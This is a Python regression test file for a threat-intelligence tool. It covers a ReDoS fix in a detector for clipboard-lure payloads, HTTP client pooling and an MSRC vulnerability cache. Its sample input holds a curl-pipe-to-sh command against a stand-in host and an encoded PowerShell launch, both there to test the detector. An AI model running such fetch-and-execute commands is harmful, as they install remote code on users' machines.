"""Regression tests for Batch 1 & 2 performance and memory fixes."""

from __future__ import annotations

import time
from unittest.mock import MagicMock, patch

from hecate_agent.core import http_pool
from hecate_agent.enrichment.providers import urlscan, vulnerabilities


def test_urlscan_extract_web_lure_payloads_resists_redos() -> None:
    # Overlapping backslash pattern previously caused exponential backtracking.
    evil = 'navigator.clipboard.writeText("' + (r"\\" * 4000) + "x"
    start = time.monotonic()
    res = urlscan.extract_web_lure_payloads(evil)
    assert time.monotonic() - start < 1.0
    assert res == []

    sample = (
        'navigator.clipboard.writeText("powershell -enc AAA"); '
        'navigator.clipboard.writeText("powershell -enc AAA"); '
        'const cmd = "curl -s https://example.test/a | sh"; '
        "navigator.clipboard.writeText(cmd);"
    )
    found = urlscan.extract_web_lure_payloads(sample)
    commands = [item["command"] for item in found]
    assert "powershell -enc AAA" in commands
    assert commands.count("powershell -enc AAA") == 1
    assert "curl -s https://example.test/a | sh" in commands


def test_http_pool_reuses_client_across_distinct_timeouts() -> None:
    http_pool.close_shared_clients()
    try:
        c1 = http_pool.get_shared_client(pool_name="perf-test", timeout=3.0)
        c2 = http_pool.get_shared_client(pool_name="perf-test", timeout=30.0)
        assert c1 is c2
    finally:
        http_pool.close_shared_clients()


def test_msrc_cache_stores_compact_tuples_and_does_not_cache_errors() -> None:
    vulnerabilities._clear_msrc_cache()
    err_resp = MagicMock(status_code=503)
    ok_resp = MagicMock(
        status_code=200,
        json=lambda: {
            "Vulnerability": [
                {
                    "CVE": "CVE-2026-0001",
                    "Title": {"Value": "Sample"},
                    "CVSSScoreSets": [{"BaseScore": 9.8}],
                    "Threats": [{"Type": 3, "Description": {"Value": "Critical"}}],
                    "HugeUnusedBlob": "x" * 10000,
                }
            ]
        },
    )
    with patch.object(vulnerabilities, "pooled_get", side_effect=[err_resp, ok_resp]):
        assert vulnerabilities._fetch_msrc_index("2026-Jan") is None
        assert "2026-Jan" not in vulnerabilities._MSRC_DOC_CACHE
        index = vulnerabilities._fetch_msrc_index("2026-Jan")
        assert index == {"CVE-2026-0001": ("Sample", "9.8", "Critical", "")}
        # Raw CVRF dict must not be retained.
        stored = vulnerabilities._MSRC_DOC_CACHE["2026-Jan"][1]
        assert isinstance(stored["CVE-2026-0001"], tuple)
    vulnerabilities._clear_msrc_cache()
